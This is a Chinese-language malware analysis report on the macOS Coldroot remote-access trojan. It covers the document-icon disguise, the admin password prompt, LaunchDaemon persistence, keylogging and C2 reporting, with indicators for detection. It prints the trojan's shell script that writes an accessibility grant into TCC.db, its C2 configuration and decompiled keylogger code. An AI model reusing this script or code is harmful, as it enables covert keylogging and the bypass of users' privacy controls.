# [事件] OSX-ColdRoot伪装文档图标并弹系统密码框窃取辅助功能权限

* **攻击类型**：macOS 跨平台远程控制木马（RAT · Remote Access Trojan）· 伪装文本文档图标诱骗执行（Document Icon Masquerading）+ 系统认证密码框提权（`AuthorizationExecuteWithPrivileges` Credential Prompt）+ 直接修改 `TCC.db` 篡改辅助功能权限（Accessibility TCC Bypass）与系统级键盘记录
* **活跃时间与地区**：2015 年 7 月注册 `coldroot.com` 域名；2016 年 3 月存在早期源码库并上传 27 分钟 YouTube 演示视频（计划于 `2017-01-01` 正式发布售卖）；2018 年 1 月 5 日样本首次上传至 VirusTotal，2018 年 2 月 17 日 Objective-See 披露分析、2018 年 3 月 5 日 Intego 跟进报道 · 全球（C2 服务器位于澳大利亚） · 首次被发现时 VirusTotal 全部 60 款杀毒引擎检出率为 `0 / 60`，且 Apple XProtect 尚未部署对应特征
* **涉事软件与样本**：
  * **恶意家族**：OSX/Coldroot（开发者自署代号 `Coldzer0` / Skype: `Coldzer01`，WHOIS 指向 `Mohamed Osama`；支持 Windows、Linux 与 macOS 跨平台控制）
  * **伪装应用与文件**：`com.apple.audio.driver2.app`（内部二进制及配置标识为 `com.apple.audio.driver.app`，未进行代码签名，使用 macOS 标准文档图标伪装，UPX 3.09 加壳压缩）
  * **持久化与日志路径**：`/private/var/tmp/com.apple.audio.driver.app`、`/Library/LaunchDaemons/com.apple.audio.driver.plist`、`/private/var/tmp/runme.sh`、键盘记录日志文件 `/private/var/tmp/adobe_logs.log`
  * **配置文件与 C2 服务器**：配置文件 `com.apple.audio.driver.app/Contents/MacOS/conx.wol`（明文 JSON），C2 地址 `45.77.49.118:80`（HTTP 协议，互斥锁 `"MU": "CRHHrHQuw JOlybkgerD"`，受害者标识 `"VN": "Mac_Vic"`，进程名 `"PN": "com.apple.audio.driver"`）
  * **高危权限与系统数据库目标**：root 权限持久化（LaunchDaemon）、辅助功能权限（`kTCCServiceAccessibility` / `/Library/Application Support/com.apple.TCC/TCC.db`）、全局按键监听（`CGEventTapCreate`）
  * **样本 SHA-256 哈希**：`c20980d3971923a0795662420063528a43dd533d07565eb4639ee8c0ccb77fdf`（1.3 MB，Mach/i386 架构，Free Pascal Compiler `FPC 3.1.1` 编译）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：文档图标伪装与诱骗双击执行

* **行为序列与强迫交互**：
  1. 攻击者将未经数字签名的 macOS 恶意应用包命名为看似系统组件的 `com.apple.audio.driver2.app`（内部原始包名为 `com.apple.audio.driver.app`），并使用 UPX 3.09 对 Mach-O 主程序进行加壳压缩，成功绕过 VirusTotal 全部 60 款杀毒引擎检测。
  2. 为降低受害者警惕，木马将应用的主图标刻意替换为 macOS 系统标准的“文本文档”图标（document icon），并利用 Finder 默认隐藏 `.app` 扩展名的机制，使该可执行程序在桌面上看起来如同一份普通文档，诱导用户直接双击打开。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体诱饵文本（主要依赖 `com.apple.audio.driver2.app` 系统化命名与标准文本文档图标进行视觉伪装）。

#### 阶段 2：立即弹出系统认证密码框索要管理员口令

* **行为序列与强迫交互**：
  1. 受害者双击伪装成文档的 `.app` 后，程序入口 `PASCALMAIN` 首先读取同目录下的 `conx.wol` 明文 JSON 配置，随即进入安装函数 `_INSTALLMEIN_$$_INSTALL`。
  2. 为获取复制守护进程到系统目录及加载服务的权限，木马调用 `_LETMEIN_$$_EXEUTEWITHPRIVILEGES$$BOOLEAN`，底层触发苹果特权执行 API `AuthorizationExecuteWithPrivileges` 并拉起 setuid 程序 `/usr/libexec/security_authtrampoline`。
  3. 屏幕立即弹出标准的 macOS 系统认证密码框，诱导受害者输入当前管理员账户密码以“允许变更”；当受害者输入密码确认后，程序界面不展示任何文档内容，也不给出任何可见交互反馈。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 应用程序执行后立即弹出标准的 macOS 系统认证提示框，向用户索取管理员账户密码与凭据；用户提交密码后，应用不产生任何其他可见前台动作，直接在后台完成提权操作。

#### 阶段 3：LaunchDaemon 持久化与直接篡改 `TCC.db` 绕过辅助功能授权

* **行为序列与强迫交互**：
  1. 借助刚骗取到的 root 权限（`user: 0`），木马通过 `/bin/cp` 将自身完整复制到隐藏临时目录 `/private/var/tmp/com.apple.audio.driver.app`。
  2. 木马从二进制内置模板生成并写入 `/Library/LaunchDaemons/com.apple.audio.driver.plist`（配置 `KeepAlive=true`、`RunAtLoad=true`、`UserName=root`），随后调用 `/bin/launchctl load` 加载该守护进程，确保系统每次重启均以 root 权限自动运行。
  3. 为在不触发明显“辅助功能授权弹窗”的情况下实现全局键盘监听，木马创建并执行脚本 `/private/var/tmp/runme.sh`：先创建兼容旧版系统的 `/private/var/db/.AccessibilityAPIEnabled` 标记文件，再调用 `sqlite3` 直接向系统隐私数据库 `/Library/Application Support/com.apple.TCC/TCC.db` 插入 `kTCCServiceAccessibility` 授权记录（在 macOS Sierra 及以上版本中因 SIP 保护而写入受阻，但在未受 SIP 保护的旧版系统中可直接静默获得辅助功能权限）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段额外诱骗文案（此阶段旨在通过直接写入 `TCC.db` 规避系统原生的辅助功能授权提示弹窗）。

![阶段 3 实景（报告原图）：Objective-See 报告中展示直接修改 TCC.db 以规避系统辅助功能授权弹窗（“...would like to control this computer using accessibility features.”）的技术原理图](../../../../assets/report_screenshots/p2_cred/objective-see-org-bce2a03cc6_b12702f0.png)

#### 阶段 4：系统级键盘记录、主机画像与全功能远控窃密

* **行为序列与强迫交互**：
  1. 持久化完成后，木马启动线程 `_KEYLOSER$_$TKEYLOGGERTHREAD`，调用 macOS `CoreGraphics` 框架下的 `CGEventTapCreate` 创建全局事件监听点并加入 `CFRunLoop`，持续捕获受害者输入的全部击键内容（包括网银登录密码等敏感凭据），写入伪装成 Adobe 日志的文件 `/private/var/tmp/adobe_logs.log`。
  2. 随后木马启动主通信线程 `TMAINCLIENTTHREAD`，调用 `sw_vers`、`uname -m`、`id -F` 等命令采集主机信息并组装 JSON 数据包回传至位于澳大利亚的 C2 服务器（`45.77.49.118:80`）。
  3. 在空闲心跳期间，木马持续向 C2 上报用户当前前台活动窗口名称（如 `Calculator`、`Safari`、`Terminal`），并等待接收远控指令，可执行列举/重命名/删除文件与目录、枚举/启动/查杀进程、上传与下载文件、通过 `REMOTEDESKTOPTHREAD` 持续截取并推流桌面实时画面以及关机等操作。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段诱骗话术。

---

### 真实样本静态逆向与代码对抗特征

* **VirusTotal 零检出与 `TCC.db` 特征检索**：Objective-See 通过在 VirusTotal 检索引用 `TCC.db` 的 Mach-O 文件发现本样本（SHA-256: `c20980d3971923a0795662420063528a43dd533d07565eb4639ee8c0ccb77fdf`），2018 年 1 月初次上传时检出率为 `0 / 60`；二进制内嵌静态字符串直接包含 `TCC.db` 的 SQL 注入语句：

![报告原图：VirusTotal Intelligence 检索 TCC.db 命中的包含 OSX/Coldroot 在内的未检出样本列表（可见 c20980... 检出率为 0/60）](../../../../assets/report_screenshots/p2_cred/objective-see-org-bce2a03cc6_5232befd.png)

```text
__const:001D2804  text "UTF-16LE", 'touch /private/var/db/.AccessibilityAPIEnabled && s'
__const:001D2804  text "UTF-16LE", 'qlite3 "/Library/Application Support/com.apple.TCC/'
__const:001D2804  text "UTF-16LE", 'TCC.db" "INSERT or REPLACE INTO access (service, cl'
__const:001D2804  text "UTF-16LE", 'ient, client_type, allowed, prompt_count) VALUES (',27h
__const:001D2804  text "UTF-16LE", 'kTCCServiceAccessibility',27h,', ',27h,0
```

* **UPX 加壳与 Free Pascal 跨平台编译特征**：主二进制采用 `UPX 3.09` 压缩（`3292828 <- 983040`，Mach/i386，可通过 `upx -d` 脱壳），入口由 `_main` 跳转至 `_FPC_SYSTEMMAIN` 与 `_PASCALMAIN`，内置 `FPC 3.1.1 [2016/04/09] for i386 - Darwin` 及 `Typhon LCL: 5.7` 字符串，并残留作者调试签名 `"Coded By Coldzer0 / Skype:Coldzer01 "`。注：由于 UPX 打包缺陷，该样本在 macOS High Sierra 10.13.3 环境中会触发 `Malformed Mach-o file (0x00000058)` 报错而无法运行。
* **外置明文配置（`conx.wol`）与 LaunchDaemon 持久化脚本**：

```json
{
  "PO": 80,
  "HO": "45.77.49.118",
  "MU": "CRHHrHQuw JOlybkgerD",
  "VN": "Mac_Vic",
  "LN": "adobe_logs.log",
  "KL": true,
  "RN": true,
  "PN": "com.apple.audio.driver"
}
```

```sh
#!/bin/sh
touch /private/var/db/.AccessibilityAPIEnabled &&
sqlite3 "/Library/Application Support/com.apple.TCC/TCC.db" "INSERT or
  REPLACE INTO access (service, client, client_type, allowed, prompt_count)
  VALUES ('kTCCServiceAccessibility', 'com.apple.audio.driver', 0, 1, 0);"
```

* **CoreGraphics 事件监听键盘记录与 C2 远控实现**：

```c
int sub_6a950(int arg0, int arg1, int arg2, int arg3, int arg4) {
  eax = CGEventTapCreate(0x1, 0x0, 0x0, 0x1c00, 0x0, sub_6a3d0);
  if (eax != 0x0) {
    CFRunLoopAddSource(CFRunLoopGetCurrent(),
      CFMachPortCreateRunLoopSource(**_kCFAllocatorDefault, var_4, 0x0), **_kCFAllocatorDefault); // _kCFRunLoopCommonModes
    CGEventTapEnable(0x1, 0x1);
    CFRunLoopRun();
  }
  return eax;
}
```

*(注：反编译代码中 `CFRunLoopAddSource` 实际传参为 `**_kCFRunLoopCommonModes`，回调 `sub_6a3d0` 将按键格式化写入 `adobe_logs.log`；远控线程 `_NEWCONNECTIONS_$$_PROCESSPACKET` 通过 `unlink` 删除文件、通过 `REMOTEDESKTOPTHREAD` 循环调用 `_REMOTEDESKTOP_$$_GETSHOT` 推流桌面截图，并在上线时发送 `{"Ver":1,"RAM":0,"CAM":false,"Serial":"x86_64\n","PCName":"user\n - user","OS":"Mac OS X10.13.2","ID":"Mac_Vic","AW":"N\/A","AV":"N\/A"}`。)*

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Tearing Apart the Undetected (OSX)Coldroot RAT - Objective-See](https://objective-see.org/blog/blog_0x2A.html)
  * [OSX/Coldroot and the RAT invasion - Intego](https://www.intego.com/mac-security-blog/osxcoldroot-and-the-rat-invasion)
